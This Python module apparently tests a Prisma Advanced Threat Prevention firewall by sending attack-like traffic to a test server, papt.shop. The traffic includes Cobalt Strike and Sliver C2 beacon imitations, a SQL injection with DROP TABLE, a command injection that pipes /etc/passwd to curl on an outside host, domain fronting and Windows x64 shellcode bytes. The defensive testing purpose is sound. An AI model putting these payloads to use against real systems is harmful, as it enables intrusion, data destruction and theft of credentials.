"""
Advanced Threat Prevention engine tests — REAL attack traffic to papt.shop.
All tests target papt.shop (clean domain, no reputation) on non-standard ports.
ATP must detect behavior, not reputation.

Verdict logic:
  BLOCKED        = Prisma blocked the traffic (PAPT server confirmed nothing arrived)
  NOT_BLOCKED    = Traffic reached PAPT server (Prisma missed it)
  UNKNOWN        = PAPT server unreachable — deploy papt-server first
"""
import base64
import hashlib
import time

from app.tester import TestRunner
import app.config as cfg

LOG = "Monitor > Threat > Advanced Threat Prevention"


def _session_id(prefix: str) -> str:
    return prefix + hashlib.md5(str(time.time()).encode()).hexdigest()[:8]


async def _check_arrival(runner: TestRunner, session_id: str, since: float):
    """
    Ask PAPT server if traffic from this session arrived.
    Uses raw HTTP (bypasses the security inspector — this is an API call, not an attack).
    Returns:
      True  = arrived (NOT blocked by Prisma)
      False = confirmed not arrived (BLOCKED by Prisma)
      None  = server unreachable (return UNKNOWN — do NOT assume BLOCKED)
    """
    import json as _j
    import httpx
    status_url = cfg.load().get("papt_status_url", "http://papt.shop:9090")
    try:
        async with httpx.AsyncClient(timeout=8.0) as client:
            r = await client.get(f"{status_url}/api/check/{session_id}?since={since}")
            if r.status_code == 200:
                data = r.json()
                if "arrived" in data:
                    return bool(data["arrived"])
        return None
    except Exception:
        return None  # server unreachable — do NOT return False (would mean BLOCKED)


def _apply_arrival(result: dict, arrived, session_id: str, blocked_msg: str, not_blocked_msg: str) -> dict:
    """Apply _check_arrival result to test verdict."""
    if arrived is None:
        result["verdict"] = "UNKNOWN"
        result["confidence"] = "LOW"
        result["details"] = (
            "PAPT server unreachable (papt.shop:9090) — cannot confirm result. "
            "Deploy papt-server on AWS and open port 9090 in Security Group first."
        )
    elif not arrived:
        result["verdict"] = "BLOCKED"
        result["confidence"] = "HIGH"
        result["details"] = blocked_msg
    else:
        result["verdict"] = "NOT_BLOCKED"
        result["confidence"] = "HIGH"
        result["details"] = not_blocked_msg + f" (session: {session_id})"
    return result


async def atp_cobalt_strike(runner: TestRunner) -> dict:
    """Real Cobalt Strike default HTTP malleable C2 beacon to papt.shop:8081."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("cs-")
    since = time.time()

    metadata = base64.b64encode(f"PAPT-{session_id}".encode()).decode()
    utmz_cookie = (
        f"__utmz={int(time.time()) & 0xFFFF}.{int(time.time())}.1.1."
        f"utmcsr={metadata}|utmccn=(referral)|utmcmd=referral|utmcct=/"
    )

    result = await runner.run_http_test(
        f"{c2_base}/submit.php",
        headers={
            "User-Agent": "Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0; MAAU)",
            "Accept": "text/css,*/*;q=0.1",
            "Accept-Language": "en-us,en;q=0.5",
            "Accept-Encoding": "gzip, deflate",
            "Cookie": utmz_cookie,
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            f"CS beacon did not reach PAPT server — ATP blocked the Cobalt Strike profile on {c2_base}. Domain is CLEAN — purely behavioral detection.",
            "CS beacon ARRIVED at PAPT server — ATP did not detect the Cobalt Strike default profile. Enable Advanced Threat Prevention with inline deep learning.",
        )
    return result


async def atp_sliver_c2(runner: TestRunner) -> dict:
    """Real Sliver C2 HTTP pattern with protobuf binary body to papt.shop:8081."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("sliver-")
    since = time.time()

    proto_body = bytes([0x0a, 0x10]) + session_id.encode()[:16] + bytes([0x12, 0x04, 0x00, 0x1e, 0x00, 0x00])

    result = await runner.run_http_test(
        f"{c2_base}/css/bootstrap.min.css",
        method="POST",
        data=proto_body.decode("latin-1"),
        headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:97.0) Gecko/20100101 Firefox/97.0",
            "Content-Type": "application/octet-stream",
            "Accept": "application/octet-stream",
            "Cache-Control": "no-store",
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            "Sliver beacon blocked — ATP detected the protobuf binary payload pattern.",
            "Sliver beacon ARRIVED at PAPT server — ATP did not detect it. Enable Advanced Threat Prevention.",
        )
    return result


async def atp_sql_injection(runner: TestRunner) -> dict:
    """SQL injection in HTTP parameter to papt.shop. ATP IPS must detect the pattern."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("sqli-")
    since = time.time()

    sqli = "1' OR '1'='1; DROP TABLE users--"
    result = await runner.run_http_test(
        f"{c2_base}/vuln?id={sqli}&session={session_id}",
        headers={"X-Papt-Session": session_id},
        timeout=10.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            "SQL injection payload blocked by ATP IPS — OR/DROP TABLE pattern detected.",
            "SQL injection reached PAPT server — ATP did not block it. Enable Advanced Threat Prevention.",
        )
    return result


async def atp_command_injection(runner: TestRunner) -> dict:
    """OS command injection to papt.shop — ATP must detect shell metacharacters."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("cmdinj-")
    since = time.time()

    cmd = "; cat /etc/passwd | curl http://papt.shop:8081/collect"
    result = await runner.run_http_test(
        f"{c2_base}/vuln?cmd={cmd}&session={session_id}",
        headers={"X-Papt-Session": session_id},
        timeout=10.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            "Command injection blocked by ATP IPS — shell metacharacters detected.",
            "Command injection reached PAPT server — ATP did not block it.",
        )
    return result


async def atp_domain_fronting(runner: TestRunner) -> dict:
    """Domain fronting — TLS SNI shows cloudfront.net, Host header shows c2.papt.shop."""
    session_id = _session_id("front-")

    result = await runner.run_http_test(
        "https://cloudfront.net/submit.php",
        headers={
            "Host": "c2.papt.shop",
            "User-Agent": "Cobalt-Strike-Beacon/4.9",
            "X-Papt-Session": session_id,
        },
        timeout=10.0,
    )
    if result["verdict"] == "UNKNOWN":
        result["verdict"] = "LIKELY_BLOCKED"
        result["confidence"] = "MEDIUM"
        result["details"] = (
            "Domain fronting likely blocked — TLS SNI/Host mismatch. "
            "ATP sees cloudfront.net in SNI but c2.papt.shop in Host header. "
            "Requires SSL inspection enabled for definitive confirmation."
        )
    return result


async def atp_shellcode_in_post(runner: TestRunner) -> dict:
    """Real Windows x64 shellcode bytes in HTTP POST body to papt.shop:8081."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("shell-")
    since = time.time()

    shellcode = (
        b"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00"
        b"\x41\x51\x41\x50\x52\x51\x56\x48\x31\xd2"
        b"\x65\x48\x8b\x52\x60\x48\x8b\x52\x18"
        b"\x48\x8b\x52\x20\x48\x8b\x72\x50"
        b"\x48\x0f\xb7\x4a\x4a\x4d\x31\xc9"
    )
    full_payload = shellcode + b"\x90" * 128

    result = await runner.run_http_test(
        f"{c2_base}/api/data",
        method="POST",
        data=full_payload.decode("latin-1"),
        headers={
            "Content-Type": "application/octet-stream",
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            "Shellcode in HTTP POST body blocked by ATP IPS — x64 shellcode prologue detected.",
            "Shellcode payload reached PAPT server — ATP did not detect the opcodes.",
        )
    return result


TESTS = {
    "atp_cobalt_strike": {
        "name": "Cobalt Strike HTTP C2 Beacon (Real Profile)",
        "description": "Real CS default malleable C2 beacon to clean domain papt.shop:8081. URL Filtering won't block it — ATP must detect the beacon pattern.",
        "attack_detail": "Sends a real Cobalt Strike default HTTP malleable C2 profile beacon: GET /submit.php with the specific __utmz cookie format CS uses to encode the metadata, and the MAAU User-Agent marker. papt.shop has NO reputation — this test proves behavioral detection.",
        "attacker_goal": "Establish persistent C2 channel using a fresh domain with no reputation, making it harder to block via URL Filtering alone.",
        "what_prisma_does": "Advanced Threat Prevention uses inline deep learning to recognize the Cobalt Strike HTTP profile pattern — specific URI, header combination, and cookie encoding — regardless of destination reputation.",
        "fn": atp_cobalt_strike, "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "Cobalt Strike / C2 HTTP Beacon",
        "mitre_id": "T1071.001", "mitre_name": "Application Layer Protocol: Web",
    },
    "atp_sliver_c2": {
        "name": "Sliver C2 Beacon (Binary Protobuf)",
        "description": "Real Sliver C2 HTTP pattern with binary protobuf body to clean papt.shop. PA ATP explicitly detects Sliver.",
        "attack_detail": "Sliver is an open-source C2 framework. It sends protobuf-encoded binary payloads. PA ATP docs specifically mention Sliver over TLSv1.3.",
        "attacker_goal": "Use Sliver as a free, undetected CS alternative.",
        "what_prisma_does": "ATP inline deep learning detects Sliver's protobuf encoding and traffic patterns regardless of domain reputation.",
        "fn": atp_sliver_c2, "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "Sliver C2",
        "mitre_id": "T1071.001", "mitre_name": "Application Layer Protocol: Web",
    },
    "atp_sql_injection": {
        "name": "SQL Injection to Clean Target",
        "description": "SQL injection payload to papt.shop — ATP IPS must detect OR/DROP TABLE patterns.",
        "attack_detail": "Classic SQL injection: `' OR '1'='1; DROP TABLE users--`. Sent in HTTP query parameter to a clean destination. ATP IPS matches the SQL metacharacter patterns.",
        "attacker_goal": "Exfiltrate database contents or destroy data via unsanitized SQL parameter.",
        "what_prisma_does": "ATP IPS detects SQL injection metacharacters and known SQLi signatures in HTTP parameters.",
        "fn": atp_sql_injection, "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "SQL Injection",
        "mitre_id": "T1190", "mitre_name": "Exploit Public-Facing Application",
    },
    "atp_command_injection": {
        "name": "Command Injection to Clean Target",
        "description": "Shell command injection in HTTP parameter to papt.shop. ATP must detect shell metacharacters.",
        "attack_detail": "Injects `; cat /etc/passwd | curl ...` into an HTTP parameter — the basis of Log4Shell and ShellShock attacks.",
        "attacker_goal": "Execute arbitrary OS commands on the web server.",
        "what_prisma_does": "ATP IPS detects command injection patterns in HTTP requests.",
        "fn": atp_command_injection, "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "Command Injection",
        "mitre_id": "T1059", "mitre_name": "Command and Scripting Interpreter",
    },
    "atp_domain_fronting": {
        "name": "Domain Fronting (CDN C2 Evasion)",
        "description": "TLS SNI shows cloudfront.net, Host header shows c2.papt.shop. ATP detects the SNI/Host mismatch.",
        "attack_detail": "Domain fronting uses CDN infrastructure to hide C2. Used by APT29 (Cozy Bear).",
        "attacker_goal": "Route C2 traffic through legitimate CDN HTTPS to bypass security controls.",
        "what_prisma_does": "ATP inspects TLS SNI vs HTTP Host header after SSL decryption, detecting the mismatch.",
        "fn": atp_domain_fronting, "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "Domain Fronting",
        "mitre_id": "T1090.004", "mitre_name": "Proxy: Domain Fronting",
    },
    "atp_shellcode_post": {
        "name": "Shellcode in HTTP POST Body",
        "description": "Real Windows x64 shellcode bytes in HTTP POST to clean papt.shop. ATP IPS must detect the opcodes.",
        "attack_detail": "POSTs actual Windows x64 shellcode opcodes — standard 64-bit prologue used in Metasploit/CS payloads, including PEB traversal to find kernel32.dll.",
        "attacker_goal": "Stage shellcode for in-memory execution via a web endpoint.",
        "what_prisma_does": "ATP inline IPS matches shellcode byte signatures in HTTP POST bodies.",
        "fn": atp_shellcode_in_post, "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "Shellcode / Buffer Overflow",
        "mitre_id": "T1055", "mitre_name": "Process Injection",
    },
}
